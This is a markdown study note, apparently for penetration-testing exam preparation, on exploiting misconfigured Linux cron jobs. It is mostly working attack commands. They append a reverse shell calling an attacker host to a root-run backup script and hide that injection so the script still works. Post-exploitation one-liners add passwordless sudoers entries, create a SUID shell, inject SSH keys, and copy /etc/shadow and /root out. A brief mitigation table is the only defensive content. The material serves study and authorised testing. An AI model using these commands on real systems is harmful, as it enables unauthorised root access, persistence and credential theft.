```markdown
---
tags:
  - cpts
  - penetration-testing
  - cron-job-abuse
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Cron Job Abuse

> **🎯 Objective:** Identify and exploit misconfigured cron jobs for privilege escalation.

---

## 📋 Overview

Misconfigured cron jobs running as root with writable scripts provide privilege escalation opportunities through script modification and command injection.

**Key Concepts:**
- Cron job enumeration
- Script modification
- Timing analysis
- Stealth modifications

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# System cron jobs
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/
ls -la /etc/cron.hourly/
ls -la /etc/cron.weekly/
ls -la /etc/cron.monthly/

# User cron jobs
crontab -l
ls -la /var/spool/cron/crontabs/
```

### Service-Specific Enumeration
```bash
# World-writable files that could be cron scripts
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null

# Common backup/maintenance script locations
find /opt /usr/local -name "*.sh" -perm -o+w 2>/dev/null
find /home -name "backup*" -type f 2>/dev/null
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `*.sh` | Potential cron scripts |
| `cron*` directories | System cron jobs |
| `/var/spool/cron/crontabs/*` | User cron jobs |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Writable cron scripts running as root | Full system compromise | High |
| Cron jobs executing sensitive commands | Data exfiltration | Medium |

### Misconfiguration Checklist
- [ ] Cron jobs with writable scripts
- [ ] World-writable files in common script locations
- [ ] Sensitive commands executed by cron

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Script Modification
```bash
# Identify writable script
ls -la /dmz-backups/backup.sh
# Backup original (IMPORTANT!)
cp /dmz-backups/backup.sh /tmp/backup.sh.bak
# Append reverse shell
echo 'bash -i >& /dev/tcp/attacker_ip/443 0>&1' >> /dmz-backups/backup.sh

# Setup listener
nc -lnvp 443
```

### Attack Vector 2: Timing Analysis
```bash
# Check backup file timestamps to determine frequency
ls -la /dmz-backups/
# Look for patterns:
# www-backup-2020831-02:24:01.tgz
# www-backup-2020831-02:27:01.tgz  # Every 3 minutes!
# www-backup-2020831-02:30:01.tgz
```

### Attack Vector 3: Stealth Modifications
```bash
#!/bin/bash
SRCDIR="/var/www/html"
DESTDIR="/dmz-backups/"
FILENAME=www-backup-$(date +%-Y%-m%-d)-$(date +%-T).tgz
tar --absolute-names --create --gzip --file=$DESTDIR$FILENAME $SRCDIR
bash -i >& /dev/tcp/10.10.14.3/443 0>&1  # Added line
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Add user to sudoers
echo 'echo "user ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers' >> script.sh

# Create SUID binary
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> script.sh

# SSH key injection
echo 'mkdir -p /root/.ssh; echo "ssh-rsa AAAA..." >> /root/.ssh/authorized_keys' >> script.sh
```

### Persistence & Lateral Movement
```bash
# Copy sensitive files
echo 'cp /etc/shadow /tmp/shadow_copy; chmod 644 /tmp/shadow_copy' >> script.sh

# Exfiltrate data
echo 'tar czf /tmp/root_data.tar.gz /root/' >> script.sh
```

---

## 🗺️ Exam Mental Model

```text
Cron Job Abuse -> Misconfigured Cron Jobs -> Writable Scripts -> Privilege Escalation
```

> [!SUCCESS] Cron Job Abuse Rule of Thumb
> Look for writable scripts in cron directories and common backup locations.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Misconfigured cron jobs | Monitor file permissions and script modifications | Restrict write access to cron scripts, use SELinux/AppArmor |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Cron jobs running as root with writable scripts are high-risk.
> 2. Timing analysis can reveal execution frequency.
> 3. Stealth modifications preserve original functionality while injecting malicious payloads.

---

## 🔗 Related Topics

- [[cron-job-abuse]]
- [[script-injection]]
- [[privilege-escalation]]

---

## 🧪 Practice

- [ ] HTB Room: CronJob
- [ ] CTF Challenge: CronExploit
- [ ] Reproduce exploit manually without tools
```